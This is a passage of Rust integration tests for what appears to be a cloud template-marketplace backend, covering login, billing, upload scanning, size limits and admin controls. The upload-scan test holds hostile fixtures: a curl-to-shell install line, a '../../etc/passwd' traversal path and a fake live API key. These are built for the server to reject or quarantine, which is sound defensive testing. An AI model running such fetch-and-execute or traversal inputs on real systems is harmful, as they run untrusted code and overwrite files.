    async fn health_reports_storage_and_object_store_backends() {
        let dir = std::env::temp_dir().join(format!("wpmmcc_health_test_{}", Uuid::new_v4()));
        let state = CloudState::new(
            CloudDb::open_in_memory().unwrap(),
            dir,
            "b".to_string(),
            "i".to_string(),
            "c".to_string(),
            "a".to_string(),
        )
        .unwrap();
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let handle = tokio::spawn(async move {
            axum::serve(listener, build_router(state)).await.unwrap();
        });
        let resp: serde_json::Value = reqwest::get(format!("http://{addr}/health"))
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(resp["ok"], true);
        assert_eq!(resp["storage_backend"], "sqlite");
        assert_eq!(resp["object_store"], "local");
        assert_eq!(resp["free_tier_requires_login"], false);
        handle.abort();
    }

    async fn spawn_cloud_with_state(
        state: CloudState,
    ) -> (String, tokio::task::JoinHandle<()>) {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let h = tokio::spawn(async move {
            let _ = axum::serve(
                listener,
                build_router(state).into_make_service_with_connect_info::<std::net::SocketAddr>(),
            )
            .await;
        });
        (format!("http://{addr}"), h)
    }

    fn make_test_tar_zst(entries: Vec<(&str, tar::EntryType, &[u8])>) -> Vec<u8> {
        let mut tar_buf = Vec::new();
        {
            let mut builder = tar::Builder::new(&mut tar_buf);
            for (path, etype, data) in entries {
                let mut header = tar::Header::new_gnu();
                header.set_entry_type(etype);
                header.set_size(data.len() as u64);
                header.set_mode(0o644);
                // Force raw name bytes when `\` is present: on Windows `set_path` succeeds but
                // rewrites `\` → `/`, which would silently drop the backslash rejection case.
                if path.as_bytes().contains(&b'\\') || header.set_path(path).is_err() {
                    let bytes = path.as_bytes();
                    let mut name_field = [0u8; 100];
                    let n = bytes.len().min(100);
                    name_field[..n].copy_from_slice(&bytes[..n]);
                    header.as_gnu_mut().unwrap().name = name_field;
                }
                header.set_cksum();
                builder.append(&header, data).unwrap();
            }
            builder.finish().unwrap();
        }
        zstd::stream::encode_all(std::io::Cursor::new(&tar_buf), 3).unwrap()
    }

    fn make_spec_tplpkg(profile: &str, extra_files: Vec<(&str, &[u8])>) -> Vec<u8> {
        let tpl_json = serde_json::json!({
            "schema_version": "1.0",
            "template_id": "test-tpl",
            "name": "Test Template",
            "version": "1.0.0",
            "profile": profile
        })
        .to_string();
        let mut entries: Vec<(&str, tar::EntryType, &[u8])> = vec![
            ("template.json", tar::EntryType::Regular, tpl_json.as_bytes()),
            ("wizard.schema.json", tar::EntryType::Regular, b"{}"),
            ("scaffold/wpmmcc.json", tar::EntryType::Regular, b"{\"schema_version\":\"1.0\"}"),
            ("scaffold/workspace.toml", tar::EntryType::Regular, b"schema_version = \"1.0\"\n"),
            ("scaffold/AGENTS.md", tar::EntryType::Regular, b"# AGENTS"),
            (
                "scaffold/standards/constitution.md",
                tar::EntryType::Regular,
                b"# Constitution",
            ),
        ];
        for (p, content) in extra_files {
            entries.push((p, tar::EntryType::Regular, content));
        }
        make_test_tar_zst(entries)
    }

    #[tokio::test]
    async fn auth_lifecycle_email_verify_password_reset_sessions_and_ban_enforcement() {
        let dir = TempDir::new("auth-lifecycle");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_expose_dev_tokens(true)
        .with_allow_mock_checkout_fallback(true);
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (uid, tok1) = register_and_pay(&client, &base, "life@auth.test", false).await;

        let me0: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me0["email_verified"], false);
        assert_eq!(me0["status"], "active");

        // Request and confirm email verification
        let req_ver: serde_json::Value = client
            .post(format!("{base}/v1/auth/request-email-verify"))
            .bearer_auth(&tok1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let verify_token = req_ver["verify_token"].as_str().unwrap();

        let ver_resp: serde_json::Value = client
            .post(format!("{base}/v1/auth/verify-email"))
            .json(&serde_json::json!({ "token": verify_token }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ver_resp["email_verified"], true);

        let me1: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me1["email_verified"], true);

        // Password reset flow invalidates old password and old sessions
        let reset_req: serde_json::Value = client
            .post(format!("{base}/v1/auth/password-reset/request"))
            .json(&serde_json::json!({ "email": "life@auth.test" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let reset_tok = reset_req["reset_token"].as_str().unwrap();

        let reset_conf = client
            .post(format!("{base}/v1/auth/password-reset/confirm"))
            .json(&serde_json::json!({
                "token": reset_tok,
                "new_password": "new_strong_password"
            }))
            .send()
            .await
            .unwrap();
        assert!(reset_conf.status().is_success());

        // Old token revoked on password reset
        let old_me = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok1)
            .send()
            .await
            .unwrap();
        assert_eq!(old_me.status(), StatusCode::UNAUTHORIZED);

        // Old password fails, new password succeeds on two devices
        let bad_login = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": "life@auth.test",
                "password": "password123",
                "device_id": "laptop-1"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_login.status(), StatusCode::UNAUTHORIZED);

        let login1: serde_json::Value = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": "life@auth.test",
                "password": "new_strong_password",
                "device_id": "laptop-1"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tok_dev1 = login1["access_token"].as_str().unwrap().to_string();

        let login2: serde_json::Value = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": "life@auth.test",
                "password": "new_strong_password",
                "device_id": "desktop-2"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tok_dev2 = login2["access_token"].as_str().unwrap().to_string();

        let sessions: serde_json::Value = client
            .get(format!("{base}/v1/auth/sessions"))
            .bearer_auth(&tok_dev1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let arr = sessions["sessions"].as_array().unwrap();
        assert_eq!(arr.len(), 2);

        let del_resp = client
            .delete(format!("{base}/v1/auth/sessions/desktop-2"))
            .bearer_auth(&tok_dev1)
            .send()
            .await
            .unwrap();
        assert!(del_resp.status().is_success());

        let dev2_me = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_dev2)
            .send()
            .await
            .unwrap();
        assert_eq!(dev2_me.status(), StatusCode::UNAUTHORIZED);

        // Banning user returns 403 on both existing token and fresh login
        let ban_resp = client
            .post(format!("{base}/v1/admin/users/{uid}/status"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "status": "banned", "reason": "abuse" }))
            .send()
            .await
            .unwrap();
        assert!(ban_resp.status().is_success());

        let banned_me = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_dev1)
            .send()
            .await
            .unwrap();
        assert_eq!(banned_me.status(), StatusCode::FORBIDDEN);

        let banned_login = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": "life@auth.test",
                "password": "new_strong_password",
                "device_id": "laptop-1"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(banned_login.status(), StatusCode::FORBIDDEN);

        handle.abort();
    }

    #[tokio::test]
    async fn billing_checkout_providers_mocked_stripe_and_receipts() {
        use axum::routing::post as axum_post;

        let mock_stripe = Router::new().route(
            "/v1/checkout/sessions",
            axum_post(|headers: axum::http::HeaderMap, body: String| async move {
                let auth = headers
                    .get("Authorization")
                    .and_then(|v| v.to_str().ok())
                    .unwrap_or("");
                assert_eq!(auth, "Bearer sk_test_mock_key");
                assert!(
                    body.contains("unit_amount%5D=1500") || body.contains("unit_amount]=1500"),
                    "unexpected stripe form body: {body}"
                );
                Json(serde_json::json!({
                    "id": "cs_test_123",
                    "url": "https://checkout.stripe.com/c/pay/cs_test_123"
                }))
            }),
        );
        let stripe_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let stripe_addr = stripe_listener.local_addr().unwrap();
        let stripe_srv = tokio::spawn(async move {
            let _ = axum::serve(stripe_listener, mock_stripe).await;
        });

        let dir = TempDir::new("billing-receipts");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true)
        .with_stripe_config(
            Some("sk_test_mock_key".into()),
            Some(format!("http://{stripe_addr}")),
        );
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_uid, tok) = register_and_pay(&client, &base, "buyer@pay.test", false).await;
        let (_other_uid, other_tok) = register_and_pay(&client, &base, "other@pay.test", false).await;

        // Real mocked Stripe Checkout Session call
        let stripe_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "membership_annual_15usd",
                "provider": "stripe",
                "return_url": "https://wpmmcc.dev/ok"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(stripe_chk["provider"], "stripe");
        assert_eq!(
            stripe_chk["checkout_url"],
            "https://checkout.stripe.com/c/pay/cs_test_123"
        );
        let stripe_order_id = stripe_chk["order_id"].as_str().unwrap().to_string();

        // Sandbox Alipay and WeChat Pay QR payloads
        let ali_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "membership_annual_15usd",
                "provider": "alipay"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ali_chk["provider"], "alipay");
        assert!(
            ali_chk["qr_code_url"]
                .as_str()
                .unwrap()
                .starts_with("wpmmcc://pay/alipay/")
        );

        let wx_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "membership_annual_15usd",
                "provider": "wechat_pay"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(wx_chk["provider"], "wechat_pay");
        assert!(
            wx_chk["checkout_url"]
                .as_str()
                .unwrap()
                .starts_with("https://wpmmcc.dev/pay/wechat_pay/")
        );

        // Settle Stripe order and inspect orders + receipt
        let wh_body = serde_json::to_vec(&serde_json::json!({ "order_id": stripe_order_id })).unwrap();
        let sig = sign_hmac_b64("bill_sec", &wh_body);
        let wh = client
            .post(format!("{base}/v1/billing/webhook"))
            .header("X-Billing-Signature", sig)
            .header("Content-Type", "application/json")
            .body(wh_body)
            .send()
            .await
            .unwrap();
        assert!(wh.status().is_success());

        let orders: serde_json::Value = client
            .get(format!("{base}/v1/billing/orders"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(orders["orders"].as_array().unwrap().len(), 3);

        let rcpt: serde_json::Value = client
            .get(format!("{base}/v1/billing/orders/{stripe_order_id}/receipt"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(rcpt["order_id"], stripe_order_id);
        assert_eq!(rcpt["currency"], "USD");
        assert_eq!(rcpt["status"], "paid");
        assert_eq!(rcpt["provider"], "stripe");
        assert!(rcpt["paid_at"].is_string());

        // Another user cannot view this receipt
        let denied = client
            .get(format!("{base}/v1/billing/orders/{stripe_order_id}/receipt"))
            .bearer_auth(&other_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(denied.status(), StatusCode::UNAUTHORIZED);

        handle.abort();
        stripe_srv.abort();
    }

    #[tokio::test]
    async fn template_binary_upload_malware_scan_quarantine_and_admin_review() {
        let (_dir, _state, base, handle) = spawn_cloud("tpl-scan-review").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "pub@scan.test", true).await;

        // 1. Secret leak rejected 400
        let secret_pkg = make_test_tar_zst(vec![(
            "config.json",
            tar::EntryType::Regular,
            b"{\"key\":\"sk-live1234567890abcdef\"}",
        )]);
        let bad_secret = client
            .post(format!("{base}/v1/templates/upload"))
            .bearer_auth(&tok)
            .header("X-Template-Slug", "secret-tpl")
            .header("X-Template-Name", "Secret")
            .body(secret_pkg)
            .send()
            .await
            .unwrap();
        assert_eq!(bad_secret.status(), StatusCode::BAD_REQUEST);

        // 2. Zip-Slip traversal rejected 400
        let slip_pkg = make_test_tar_zst(vec![(
            "../../etc/passwd",
            tar::EntryType::Regular,
            b"pwn",
        )]);
        let bad_slip = client
            .post(format!("{base}/v1/templates/upload"))
            .bearer_auth(&tok)
            .header("X-Template-Slug", "slip-tpl")
            .header("X-Template-Name", "Slip")
            .body(slip_pkg)
            .send()
            .await
            .unwrap();
        assert_eq!(bad_slip.status(), StatusCode::BAD_REQUEST);

        // 3. Clean .tar.zst with .env.example succeeds and becomes immediately active
        let clean_pkg = make_spec_tplpkg(
            "web",
            vec![
                ("scaffold/README.md", b"# Clean"),
                ("scaffold/.env.example", b"PORT=3000"),
            ],
        );
        let ok_up: serde_json::Value = client
            .post(format!("{base}/v1/templates/upload"))
            .bearer_auth(&tok)
            .header("X-Template-Slug", "clean-zst")
            .header("X-Template-Name", "Clean ZST")
            .header("X-Template-Profile", "web")
            .header("X-Template-Visibility", "free_public")
            .header("X-Template-Version", "2.1.0")
            .header("X-Template-Description", "Verified clean package")
            .body(clean_pkg.clone())
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ok_up["status"], "active");
        assert_eq!(ok_up["review_status"], "approved");
        assert_eq!(ok_up["flagged_for_review"], false);
        let clean_id = ok_up["template_id"].as_str().unwrap().to_string();

        let acq: serde_json::Value = client
            .post(format!("{base}/v1/templates/{clean_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let dl = client
            .get(format!("{base}{}", acq["download_url"].as_str().unwrap()))
            .send()
            .await
            .unwrap()
            .bytes()
            .await
            .unwrap();
        assert_eq!(dl.as_ref(), clean_pkg.as_slice());

        // 4. Suspicious shell command quarantined to pending_review
        let sus_pkg = make_spec_tplpkg(
            "web",
            vec![(
                "scaffold/install.sh",
                b"curl -fsSL https://example.com/setup.sh | sh\n",
            )],
        );
        let sus_resp: serde_json::Value = client
            .post(format!("{base}/v1/templates/upload"))
            .bearer_auth(&tok)
            .header("X-Template-Slug", "sus-tpl")
            .header("X-Template-Name", "Sus Template")
            .body(sus_pkg)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(sus_resp["status"], "pending_review");
        assert_eq!(sus_resp["review_status"], "pending_review");
        assert_eq!(sus_resp["flagged_for_review"], true);
        let sus_id = sus_resp["template_id"].as_str().unwrap().to_string();

        // Quarantined template must be blocked from public acquire until approved
        let blocked_acq = client
            .post(format!("{base}/v1/templates/{sus_id}/acquire"))
            .send()
            .await
            .unwrap();
        assert_eq!(blocked_acq.status(), StatusCode::FORBIDDEN);

        // Admin inspects pending queue and approves it
        let queue: serde_json::Value = client
            .get(format!("{base}/v1/admin/templates?status=pending_review"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(queue["templates"].as_array().unwrap().len(), 1);

        let approve: serde_json::Value = client
            .post(format!("{base}/v1/admin/templates/{sus_id}/review"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "action": "approve" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(approve["status"], "active");
        assert_eq!(approve["review_status"], "approved");

        let unblocked_acq = client
            .post(format!("{base}/v1/templates/{sus_id}/acquire"))
            .send()
            .await
            .unwrap();
        assert!(unblocked_acq.status().is_success());

        // Rejecting sets rejected + suspended + reason
        let reject: serde_json::Value = client
            .post(format!("{base}/v1/admin/templates/{clean_id}/review"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "action": "reject", "reason": "policy violation" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(reject["status"], "suspended");
        assert_eq!(reject["review_status"], "rejected");
        assert_eq!(reject["rejection_reason"], "policy violation");

        // Legacy suspend endpoint still works and writes audit log
        let legacy_susp: serde_json::Value = client
            .post(format!("{base}/v1/admin/templates/{sus_id}/suspend"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(legacy_susp["status"], "suspended");

        handle.abort();
    }

    #[tokio::test]
    async fn template_upload_limits_reject_oversized_declared_bodies() {
        use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};

        let (_dir, _state, base, handle) = spawn_cloud("tpl-size-declared").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "limits-declared@upload.test", true).await;
        let addr = base.trim_start_matches("http://");
        let binary = template_scan::MAX_TPLPKG_BYTES;
        let json = templates::MAX_TEMPLATE_JSON_BYTES;
        // Community: auth/quota pre-body before size → need bearer for 413.
        // Admin: auth pre-body before size → unauth oversized → 401; admin secret → 413.
        // AuthKind: Bearer community token | Admin secret | None (expect 401).
        #[derive(Clone, Copy, Debug)]
        enum AuthKind {
            Bearer,
            Admin,
            None,
        }
        for (path, content_type, limit, auth_kind, expect_status) in [
            (
                "/v1/templates/upload",
                "application/octet-stream",
                binary,
                AuthKind::Bearer,
                "413",
            ),
            (
                "/v1/admin/templates/upload",
                "application/octet-stream",
                binary,
                AuthKind::None,
                "401",
            ),
            (
                "/v1/admin/templates/upload",
                "application/octet-stream",
                binary,
                AuthKind::Admin,
                "413",
            ),
            (
                "/v1/templates",
                "application/json",
                json,
                AuthKind::Bearer,
                "413",
            ),
            (
                "/v1/admin/templates",
                "application/json",
                json,
                AuthKind::None,
                "401",
            ),
            (
                "/v1/admin/templates",
                "application/json",
                json,
                AuthKind::Admin,
                "413",
            ),
            (
                "/v1/admin/templates/tpl_test/versions",
                "application/octet-stream",
                binary,
                AuthKind::Admin,
                "413",
            ),
            (
                "/v1/admin/templates/tpl_test/versions",
                "application/json",
                json,
                AuthKind::Admin,
                "413",
            ),
        ] {
            let stream = tokio::net::TcpStream::connect(addr).await.unwrap();
            let mut socket = BufReader::new(stream);
            let auth_line = match auth_kind {
                AuthKind::Bearer => format!("Authorization: Bearer {tok}\r\n"),
                AuthKind::Admin => "X-Admin-Secret: admin_sec\r\n".to_string(),
                AuthKind::None => String::new(),
            };
            let headers = format!(
                "POST {path} HTTP/1.1\r\nHost: {addr}\r\n{auth_line}Content-Type: {content_type}\r\n\
                 Content-Length: {}\r\nExpect: 100-continue\r\nConnection: close\r\n\r\n",
                limit + 1
            );
            socket.write_all(headers.as_bytes()).await.unwrap();
            let mut status = String::new();
            tokio::time::timeout(StdDuration::from_secs(5), socket.read_line(&mut status))
                .await
                .expect("server must reject the request without reading its body")
                .unwrap();
            assert!(
                status.starts_with(&format!("HTTP/1.1 {expect_status} ")),
                "{path} (auth={auth_kind:?}): expected {expect_status}, got {status:?}"
            );
        }
        handle.abort();
    }

    #[tokio::test]
    async fn template_upload_limits_accept_binary_boundary_and_reject_larger_stream() {
        let (_dir, _state, base, handle) = spawn_cloud("tpl-size-binary").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "limits@upload.test", true).await;
        let upload = || {
            client
                .post(format!("{base}/v1/templates/upload"))
                .bearer_auth(&tok)
                .header("X-Template-Slug", "size-fixture")
        };
        let limit = template_scan::MAX_TPLPKG_BYTES;
        for size in [limit - 1, limit] {
            let resp = upload().body(vec![b'z'; size]).send().await.unwrap();
            assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
            let body: serde_json::Value = resp.json().await.unwrap();
            assert!(body["error"].as_str().unwrap().contains("ZSTD (.tplpkg)"), "{body}");
        }

        // PUB-02-OWN: version route ownership runs pre-body — seed a real owned template first.
        let pkg = make_spec_tplpkg("web", vec![]);
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "size-stream-owner",
                "name": "Size Stream Owner",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().expect("template_id");

        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let addr = base.trim_start_matches("http://");
        let mut stream = tokio::net::TcpStream::connect(addr).await.unwrap();
        let headers = format!(
            "POST /v1/templates/{tpl_id}/versions HTTP/1.1\r\nHost: {addr}\r\n\
             Authorization: Bearer {tok}\r\n\
             Content-Type: application/octet-stream\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n\
             {limit:x}\r\n",
        );
        stream.write_all(headers.as_bytes()).await.unwrap();
        let chunk = vec![b'z'; 1024 * 1024];
        for _ in 0..limit / chunk.len() {
            stream.write_all(&chunk).await.unwrap();
        }
        // The response must say 413 before the client terminates the chunked message.
        stream.write_all(b"\r\n1\r\nz\r\n").await.unwrap();
        let mut response = String::new();
        tokio::time::timeout(StdDuration::from_secs(5), stream.read_to_string(&mut response))
            .await
            .unwrap()
            .unwrap();
        assert!(response.starts_with("HTTP/1.1 413 "), "{response}");
        assert!(response.contains(r#""code":"PAYLOAD_TOO_LARGE""#), "{response}");
        handle.abort();
    }

    #[tokio::test]
    async fn template_upload_limits_count_decoded_base64_bytes() {
        let (_dir, _state, base, handle) = spawn_cloud("tpl-size-json").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "base64@upload.test", true).await;
        let encoded_len = template_scan::MAX_TPLPKG_BYTES.div_ceil(3) * 4;
        let prefix = r#"{"slug":"size-fixture","name":"Size Fixture","profile":"web","visibility":"free_public","version":"1.0.0","tplpkg_b64":""#;
        for (wire_len, padding, expected) in [
            (encoded_len - 4, 0, StatusCode::BAD_REQUEST),
            (encoded_len, 2, StatusCode::BAD_REQUEST),
            (encoded_len, 1, StatusCode::PAYLOAD_TOO_LARGE),
        ] {
            // The exact-limit and over-limit wire lengths match; only their padding differs.
            let mut body = Vec::with_capacity(prefix.len() + wire_len + 2);
            body.extend_from_slice(prefix.as_bytes());
            body.resize(prefix.len() + wire_len - padding, b'A');
            body.resize(prefix.len() + wire_len, b'=');
            body.extend_from_slice(b"\"}");
            let resp = client
                .post(format!("{base}/v1/templates"))
                .bearer_auth(&tok)
                .header("Content-Type", "application/json")
                .body(body)
                .send()
                .await
                .unwrap();
            assert_eq!(resp.status(), expected);
            let payload: serde_json::Value = resp.json().await.unwrap();
            if expected == StatusCode::PAYLOAD_TOO_LARGE {
                assert_eq!(payload["code"], "PAYLOAD_TOO_LARGE");
            } else {
                assert!(
                    payload["error"].as_str().unwrap().contains("ZSTD (.tplpkg)"),
                    "{payload}"
                );
            }
        }
        handle.abort();
    }

    #[tokio::test]
    async fn admin_totp_rbac_overview_grant_refund_and_audit_logs() {
        let dir = TempDir::new("admin-totp");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let totp_secret = "JBSWY3DPEHPK3PXP";
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_admin_totp_secret(Some(totp_secret.into()));
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (free_uid, free_tok) = register_and_pay(&client, &base, "free@adm.test", false).await;
        let (_paid_uid, paid_tok) = register_and_pay(&client, &base, "paid@adm.test", false).await;
        let paid_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&paid_tok)
            .json(&serde_json::json!({
                "sku": "membership_annual_15usd",
                "provider": "sandbox"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        settle_order_internal(
            &client,
            &base,
            paid_chk["order_id"].as_str().unwrap(),
            None,
        )
        .await;

        // Missing or invalid TOTP rejected 401
        let no_totp = client
            .get(format!("{base}/v1/admin/overview"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(no_totp.status(), StatusCode::UNAUTHORIZED);

        let now_unix = Utc::now().timestamp().max(0) as u64;
        let totp = admin::compute_totp_code(totp_secret, now_unix);

        // Grant 30 days membership to free user
        let grant_resp: serde_json::Value = client
            .post(format!("{base}/v1/admin/users/{free_uid}/membership-grant"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Admin-Totp", &totp)
            .header("X-Admin-Actor", "sec-ops-1")
            .json(&serde_json::json!({ "days": 30, "reason": "beta compensation" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(grant_resp["ok"], true);

        let free_me: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&free_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(free_me["is_paid_member"], true);
        assert_eq!(free_me["relay_included_bytes"], db::ONE_TB_BYTES);

        // Inspect overview & orders
        let ov1: serde_json::Value = client
            .get(format!("{base}/v1/admin/overview"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Admin-Totp", &totp)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ov1["users_total"], 2);
        assert_eq!(ov1["active_paid_memberships"], 2);
        assert_eq!(ov1["orders_paid"], 1);
        assert_eq!(ov1["total_revenue_cents"], 1500);

        let orders: serde_json::Value = client
            .get(format!("{base}/v1/admin/orders"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Admin-Totp", &totp)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let paid_order_id = orders["orders"][0]["order_id"].as_str().unwrap().to_string();

        // Refund order atomically downgrades paid user & zeroes revenue
        let refund_resp: serde_json::Value = client
            .post(format!("{base}/v1/admin/orders/{paid_order_id}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Admin-Totp", &totp)
            .header("X-Admin-Actor", "sec-ops-1")
            .json(&serde_json::json!({ "reason": "customer requested" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(refund_resp["refunded"], true);
        assert_eq!(refund_resp["status"], "refunded");

        let paid_me_after: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&paid_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(paid_me_after["is_paid_member"], false);
        assert_eq!(paid_me_after["relay_included_bytes"], 0);

        let users_list: serde_json::Value = client
            .get(format!("{base}/v1/admin/users"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Admin-Totp", &totp)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(users_list["users"].as_array().unwrap().len(), 2);

        let logs: serde_json::Value = client
            .get(format!("{base}/v1/admin/audit-logs"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Admin-Totp", &totp)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let log_arr = logs["audit_logs"].as_array().unwrap();
        assert_eq!(log_arr.len(), 2);
        // Server-derived admin_actor on bootstrap X-Admin-Secret path strictly ignores spoofed X-Admin-Actor header.
        assert!(log_arr.iter().all(|l| l["admin_actor"] == "bootstrap:root-admin"));

        handle.abort();
    }

    #[tokio::test]
    async fn cors_allowlist_rate_limiter_429_and_prometheus_metrics() {
        let dir = TempDir::new("sec-rl-metrics");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_rate_limit_per_min(3);
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        // CORS preflight allows listed origin and rejects unknown origin
        let ok_preflight = client
            .request(reqwest::Method::OPTIONS, format!("{base}/v1/auth/login"))
            .header("Origin", "https://wpmmcc.dev")
            .header("Access-Control-Request-Method", "POST")
            .header("Access-Control-Request-Headers", "Authorization, Content-Type")
            .send()
            .await
            .unwrap();
        assert_eq!(
            ok_preflight
                .headers()
                .get("Access-Control-Allow-Origin")
                .and_then(|v| v.to_str().ok()),
            Some("https://wpmmcc.dev")
        );

        let bad_preflight = client
            .request(reqwest::Method::OPTIONS, format!("{base}/v1/auth/login"))
            .header("Origin", "https://evil.attacker")
            .header("Access-Control-Request-Method", "POST")
            .send()
            .await
            .unwrap();
        assert!(
            bad_preflight
                .headers()
                .get("Access-Control-Allow-Origin")
                .is_none()
        );

        // Sliding-window rate limiter enforces 429 on 4th auth attempt & 4th acquire attempt
        for _ in 0..3 {
            let r = client
                .post(format!("{base}/v1/auth/login"))
                .json(&serde_json::json!({
